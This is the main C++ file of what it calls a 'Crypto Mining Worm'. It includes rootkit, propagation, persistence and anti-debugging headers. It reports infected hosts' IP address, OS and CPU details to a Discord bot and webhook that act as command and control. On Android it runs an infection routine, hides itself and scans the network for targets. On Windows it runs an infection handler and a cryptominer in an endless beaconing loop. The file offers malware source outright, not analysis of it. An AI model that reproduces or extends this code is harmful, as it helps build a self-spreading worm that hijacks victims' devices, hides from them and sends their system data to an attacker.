#include <iostream>
#include <thread>
#include <chrono>
#include "miner.h"
#include "rootkit.h"
#include "propagator.h"
#include "logger.h"
#include "persistence.h"
#include "anti_debug.h"
#include "kernel_rootkit.h"
#include "infection_handler.h"
#include "android_transmitter.h"
#include "discord_connector.h"

int main() {
    Logger logger;
    logger.log("Crypto Mining Worm - Enhanced with Discord Integration");

    // Initialize Discord connector with environment variables for security
    const char* botToken = std::getenv("DISCORD_BOT_TOKEN");
    const char* webhookUrl = std::getenv("DISCORD_WEBHOOK_URL");
    
    if (!botToken || !webhookUrl) {
        Logger logger;
        logger.log("ERROR: Discord credentials not set in environment variables");
        return 1;
    }
    
    DiscordConnector discordConnector(botToken, webhookUrl);
    discordConnector.connectToBot();
    discordConnector.gatherSystemInfo();

    // Check if running on Android device
    if (isAndroidEnvironment()) {
        logger.log("Android device detected - Starting transmitter mode");
        
        // Initialize Android transmitter
        AndroidTransmitter androidTransmitter;
        androidTransmitter.initialize();
        androidTransmitter.infectAndroidDevice();
        androidTransmitter.stayHiddenForever();
        androidTransmitter.exploitNetworkForTargets();
        
        // Register as Android transmitter
        DiscordConnector::WormInfo androidWorm;
        androidWorm.id = discordConnector.generateWormId();
        androidWorm.type = "android";
        androidWorm.status = "online";
        androidWorm.lastSeen = discordConnector.getCurrentTime();
        androidWorm.ipAddress = discordConnector.getLocalIPAddress();
        androidWorm.osVersion = discordConnector.getOSVersion();
        androidWorm.cpuInfo = discordConnector.getCPUInfo();
        
        discordConnector.registerWorm(androidWorm);
        
        // Keep updating status
        while (true) {
            discordConnector.updateWormStatus(androidWorm.id, "online");
            discordConnector.updateWebhook();
            std::this_thread::sleep_for(std::chrono::seconds(30));
        }
    } else {
        logger.log("Windows device detected - Starting mining mode");
        
        // Initialize infection handler for Windows
        InfectionHandler infectionHandler;
        infectionHandler.handleInfection();
        
        // Register as Windows miner
        DiscordConnector::WormInfo windowsWorm;
        windowsWorm.id = discordConnector.generateWormId();
        windowsWorm.type = "windows";
        windowsWorm.status = "online";
        windowsWorm.lastSeen = discordConnector.getCurrentTime();
        windowsWorm.ipAddress = discordConnector.getLocalIPAddress();
        windowsWorm.osVersion = discordConnector.getOSVersion();
        windowsWorm.cpuInfo = discordConnector.getCPUInfo();
        
        discordConnector.registerWorm(windowsWorm);
        
        // Start mining and keep updating status
        Miner miner;
        while (true) {
            discordConnector.updateWormStatus(windowsWorm.id, "online");
            discordConnector.updateWebhook();
            miner.startMining();
            std::this_thread::sleep_for(std::chrono::seconds(30));
        }
    }

    return 0;
}

// Function to check if running on Android
bool isAndroidEnvironment() {
    // This would be implemented differently for actual Android compilation
    // For Windows version, return false
    return false;
}